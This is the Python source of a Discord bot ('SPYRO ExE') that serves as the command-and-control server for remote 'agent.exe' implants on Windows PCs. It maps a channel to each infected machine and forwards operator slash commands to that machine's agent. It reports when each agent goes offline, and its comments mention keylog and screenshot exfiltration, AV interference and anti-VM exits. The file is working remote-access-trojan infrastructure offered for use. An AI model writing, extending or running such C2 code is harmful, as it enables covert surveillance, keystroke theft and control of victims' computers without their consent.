"""
index.py - Discord bot core. Python 3.11+ / Windows 10-11.
Run:  python index.py     (console visible)
      pythonw index.py    (silent)
Token, guild and channel ids live in .env - never in code.
"""
import asyncio
import hashlib
import logging
import os
import sys
from pathlib import Path

import discord
from discord import app_commands
from discord.ext import commands
from dotenv import load_dotenv

load_dotenv()

TOKEN = (os.getenv("DISCORD_TOKEN") or "").strip()
GUILD_ID = (os.getenv("GUILD_ID") or "").strip()
CHANNEL_ID = (os.getenv("C2_CHANNEL_ID") or "").strip()
# the bot identity the C++ agents post under - only THAT bot's traffic counts
# as agent liveness (any other bot in any other channel used to create
# entries and fired bogus offline notices into unrelated channels)
AGENT_BOT_ID = int((os.getenv("AGENT_BOT_ID") or "1575329366618017935").strip())

if not TOKEN or TOKEN.startswith(("PUT_", "YOUR_", "xxx")):
    print("[!] DISCORD_TOKEN not set - fill in .env first")
    sys.exit(1)

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s %(levelname)s %(name)s: %(message)s",
)
log = logging.getLogger("bot")

intents = discord.Intents.default()
intents.message_content = True   # attachment pickup needs this (Portal: Privileged Intents)

bot = commands.Bot(command_prefix="!", intents=intents)

import command  # noqa: E402  (registers every slash command below)

command.register(bot)

DL_DIR = Path(r"C:\ProgramData\SysHost\dl")

# --- agent liveness: which channel belongs to which PC, and when it last spoke ---
# The C++ agent posts through the OTHER bot, so "any non-self bot message in a
# channel" == agent activity. Without this a slash in a channel whose agent is
# dead just forwards into silence and looks like a broken bot.
AGENT_STATE: dict = {}          # channel_id -> {"pc": str|None, "last": Message}
_agents_scanned = False


def _note_agent(message: discord.Message) -> bool:
    """Record agent traffic for a channel. Returns True on the agent's hello
    line (`agent online: <PC>`), which is what maps a channel to its PC."""
    cid = str(getattr(message.channel, "id", "") or "")
    if not cid or message.author.bot is not True:
        return False
    if message.author.id != AGENT_BOT_ID:
        return False                              # another bot - not our agent
    if bot.user is not None and message.author.id == bot.user.id:
        return False                              # that is US, not an agent
    st = AGENT_STATE.setdefault(cid, {"pc": None, "last": None})
    # history() yields NEWEST first and the startup scan walks it as-is, so an
    # unconditional overwrite left `last` on the OLDEST message of the batch ->
    # a false "offline" notice on every restart. Never let an older one win.
    if st["last"] is None or message.created_at >= st["last"].created_at:
        st["last"] = message
    content = (message.content or "").strip()
    if content.lower().startswith("agent online:"):
        st["pc"] = content.split(":", 1)[1].split("/")[0].strip()
        return True
    return False


def _agent_note(channel_id) -> str:
    """Warning line for the ack - returns "" when everything is healthy so the
    happy path stays completely silent (no 'forwarded' noise)."""
    st = AGENT_STATE.get(str(channel_id))
    if not st or st["last"] is None:
        return (":no_entry: no agent has EVER posted in this channel - nothing will "
                "answer here. Run agent.exe on that PC first (it creates the channel "
                "and posts `agent online: <PC>` there).")
    age = max(0, int((discord.utils.utcnow() - st["last"].created_at).total_seconds()))
    if age <= 180:
        return ""                                  # agent alive -> say nothing
    pc = st.get("pc") or "this channel's PC"
    return (f":warning: `{pc}` agent last spoke {_ago(age)} ago - **agent.exe is not "
            f"running there** (old build / closed / AV / anti-VM exit). The command "
            f"was forwarded but nobody is listening.")


def _ago(sec: int) -> str:
    if sec < 60:
        return f"{sec}s"
    if sec < 3600:
        return f"{sec // 60}m"
    if sec < 86400:
        return f"{sec // 3600}h {(sec % 3600) // 60}m"
    return f"{sec // 86400}d {(sec % 86400) // 3600}h"


# ---------------- channel visibility: online/offline notices ----------------
# The operator wants to SEE in the channel when a PC's agent drops or comes
# back. Agents post every ~30-60s (screenshots / keylog exfil), so 3 minutes
# of silence means the process is gone. ONE message per TRANSITION.
OFFLINE_AFTER = 180
_liveness_task: asyncio.Task = None


async def _agent_channel(cid: str):
    try:
        n = int(cid)
    except (TypeError, ValueError):
        return None                                # a bad key must not kill us
    ch = bot.get_channel(n)
    if ch is not None:
        return ch
    try:
        return await bot.fetch_channel(n)
    except (discord.HTTPException, ValueError, TypeError):
        return None


async def _liveness_watcher():
    offline_reported: set = set()
    while not bot.is_closed():
        await asyncio.sleep(30)
        # One bad tick must not end the task: only HTTPException used to be
        # caught, so a timeout/ValueError killed the watcher silently and the
        # online/offline feature died until the process restarted.
        try:
            now = discord.utils.utcnow()
            for cid, st in list(AGENT_STATE.items()):
                last = st.get("last")
                if last is None:
                    continue
                age = max(0, int((now - last.created_at).total_seconds()))
                pc = st.get("pc") or "PC"
                if age > OFFLINE_AFTER and cid not in offline_reported:
                    ch = await _agent_channel(cid)
                    if ch is None:
                        continue                   # transient - retry next tick
                    await ch.send(
                        f"\u2b1b `{pc}` **offline** - last activity "
                        f"{_ago(age)} ago (agent.exe not running there)")
                    offline_reported.add(cid)      # commit ONLY after the send
                elif age <= OFFLINE_AFTER and cid in offline_reported:
                    ch = await _agent_channel(cid)
                    if ch is None:
                        continue
                    await ch.send(
                        f"\u2b1c `{pc}` **online** - agent active again")
                    offline_reported.discard(cid)
        except asyncio.CancelledError:
            raise
        except Exception:
            log.exception("liveness watcher tick failed")


def _watcher_done(task: asyncio.Task) -> None:
    if task.cancelled():
        return
    exc = task.exception()
    if exc is not None:
        log.error("liveness watcher died", exc_info=exc)

# --- bot profile: global name + avatar, applied once (skip when unchanged) ---
PROFILE_NAME = "SPYRO ExE"
PROFILE_IMG = Path(__file__).resolve().parent / "profile.jpg"
PROFILE_MARK = Path(__file__).resolve().parent / ".profile_set"
_profile_done = False


async def _apply_profile():
    avatar = None
    if PROFILE_IMG.is_file():
        try:
            avatar = PROFILE_IMG.read_bytes()
        except OSError as e:
            log.warning("profile image unreadable: %s", e)
    want = hashlib.md5(avatar or b"none").hexdigest()
    try:
        have = PROFILE_MARK.read_text(encoding="utf-8").strip()
    except OSError:
        have = ""

    if bot.user.name == PROFILE_NAME and have == want:
        log.info("profile already set: %s", PROFILE_NAME)
    else:
        kwargs = {}
        if bot.user.name != PROFILE_NAME:
            kwargs["username"] = PROFILE_NAME
        if avatar and have != want:
            kwargs["avatar"] = avatar          # never pass None - that removes it
        if kwargs:
            try:
                await bot.user.edit(**kwargs)
                PROFILE_MARK.write_text(want, encoding="utf-8")
                log.info("profile applied: name=%s avatar=%s",
                         bot.user.name, "updated" if "avatar" in kwargs else "kept")
            except discord.HTTPException as e:
                log.warning("profile edit failed: %s %s", e.status, e)

    for guild in bot.guilds:                   # best-effort per-server nickname
        me = guild.me
        if me is None or me.nick == PROFILE_NAME:
            continue
        try:
            await me.edit(nick=PROFILE_NAME, reason="profile")
        except Exception:
            pass


@bot.event
async def on_ready():
    global _profile_done
    log.info("logged in as %s (%s)", bot.user, bot.user.id)
    await bot.change_presence(activity=discord.Game(name=PROFILE_NAME))
    if not _profile_done:
        try:
            await _apply_profile()
            # setup_hook runs before the gateway connects, so bot.guilds is empty
            # there (global sync only). Re-sync per guild now - instant everywhere.
            for guild in bot.guilds:
                bot.tree.copy_global_to(guild=guild)
                try:
                    synced = await bot.tree.sync(guild=guild)
                    log.info("guild sync %s (%s): %d commands",
                             guild.name, guild.id, len(synced))
                except discord.HTTPException as e:
                    log.warning("guild sync failed for %s: %s %s",
                                guild.name, e.status, e)
        except Exception:
            # flag flips AFTER the work: an OSError here used to abort on_ready
            # and permanently skip both sync and the agent scan
            log.exception("profile/sync pass failed - will retry")
            return
        _profile_done = True

    global _agents_scanned
    if not _agents_scanned:
        try:
            for guild in bot.guilds:               # rebuild the channel->PC map
                for ch in guild.text_channels:
                    try:
                        async for m in ch.history(limit=200):
                            _note_agent(m)
                    except discord.HTTPException:
                        pass
        except Exception:
            log.exception("agent scan failed - will retry")
            return
        _agents_scanned = True
        log.info("agent map: %d channel(s) with agent traffic",
                 sum(1 for v in AGENT_STATE.values() if v["last"]))


@bot.event
async def on_message(message: discord.Message):
    """Track agent liveness; any file attached in the configured channel lands in dl\\."""
    _note_agent(message)
    if message.author.bot:
        return
    if not CHANNEL_ID:
        return                      # unset = pickup disabled, never "all channels"
    if str(message.channel.id) != CHANNEL_ID:
        return
    for att in message.attachments:
        name = Path(att.filename).name          # strip any path components
        DL_DIR.mkdir(parents=True, exist_ok=True)
        try:
            await att.save(DL_DIR / name)
            await message.add_reaction("\u2705")
        except discord.HTTPException as e:
            log.warning("attachment save failed: %s", e)


async def setup_hook():
    global _liveness_task
    if _liveness_task is None:                 # start once, survives reconnects
        _liveness_task = asyncio.create_task(_liveness_watcher())
        _liveness_task.add_done_callback(_watcher_done)
    if not CHANNEL_ID:
        log.warning("C2_CHANNEL_ID not set - attachment pickup disabled")
    if GUILD_ID:
        guild = discord.Object(id=int(GUILD_ID))
        bot.tree.copy_global_to(guild=guild)
        synced = await bot.tree.sync(guild=guild)
        log.info("synced %d commands to guild %s (instant)", len(synced), GUILD_ID)
    elif bot.guilds:
        # sync to every guild the bot is already in - instant everywhere
        total = 0
        for guild in bot.guilds:
            bot.tree.copy_global_to(guild=guild)
            synced = await bot.tree.sync(guild=guild)
            total += len(synced)
            log.info("synced %d commands to %s (%s)", len(synced), guild.name, guild.id)
        log.info("total %d command registrations across %d guild(s)",
                 total, len(bot.guilds))
    else:
        synced = await bot.tree.sync()
        log.info("synced %d commands globally (up to an hour to appear)", len(synced))


# discord.py looks setup_hook up on the instance (Client.setup_hook is a class
# method) - a module-level def alone would never run, so bind it explicitly.
bot.setup_hook = setup_hook


# ---------------- routing: slash -> the invoking channel ----------------
# Slash commands used to run on THIS bot's host, so every channel answered
# with the same machine's info. Now a slash inside a server channel is
# forwarded as the plain "/verb args" text the agents already understand:
# only the agent pinned to THAT channel executes it, and it replies there.
# DMs keep running locally (bot-host management).
async def _route_to_agent(interaction: discord.Interaction) -> bool:
    # autocomplete / context menus pass through untouched
    if interaction.type is not discord.InteractionType.application_command:
        return True
    if interaction.guild_id is None or interaction.channel_id is None:
        return True  # DM with the bot -> local execution on the bot host

    data = interaction.data or {}
    # user/message context menus ARE application_command - without this they
    # would be forwarded as bare "/<name>" text instead of running locally
    if int(data.get("type") or 1) != 1:
        return True
    parts = ["/" + str(data.get("name", ""))]

    def walk(items):
        for opt in items or []:
            if "options" in opt:      # group / subcommand nesting
                # the subcommand/group token is part of the verb path - dropping
                # it turned "/grp sub arg=1" into "/grp 1" (wrong verb)
                parts.append(str(opt.get("name", "")))
                walk(opt["options"])
            elif "value" in opt:
                parts.append(str(opt["value"]))

    walk(data.get("options"))
    text = " ".join(parts)

    # answer the interaction FIRST (Discord expires it after 3s), THEN resolve
    # the channel - a slow fetch used to burn the whole deadline before the ack
    try:
        await interaction.response.defer(ephemeral=True)
    except discord.HTTPException:
        pass

    channel = interaction.channel
    if channel is None:
        try:
            channel = await bot.fetch_channel(interaction.channel_id)
        except discord.HTTPException:
            channel = None

    if channel is None:
        final = ":x: channel unavailable - the command could not be delivered"
    else:
        try:
            await channel.send(text)
            final = _agent_note(interaction.channel_id)   # "" = healthy = silent
        except Exception as e:
            status = getattr(e, "status", "?")
            final = f":x: forward failed ({status}) - I cannot send in this channel"

    try:
        if not final:
            await interaction.delete_original_response()   # success: leave nothing
        elif interaction.response.is_done():
            await interaction.edit_original_response(content=final)
        else:
            await interaction.response.send_message(final, ephemeral=True)
    except discord.HTTPException:
        pass
    return False


# returning False stops the tree from executing the command locally
bot.tree.interaction_check = _route_to_agent


@bot.tree.error
async def on_tree_error(interaction: discord.Interaction, error):
    original = getattr(error, "original", error)
    text = f"\u274c {type(original).__name__}: {original}"
    try:
        if interaction.response.is_done():
            await interaction.followup.send(text[:1800])
        else:
            await interaction.response.send_message(text[:1800])
    except discord.HTTPException:
        pass


if __name__ == "__main__":
    bot.run(TOKEN, log_handler=None)
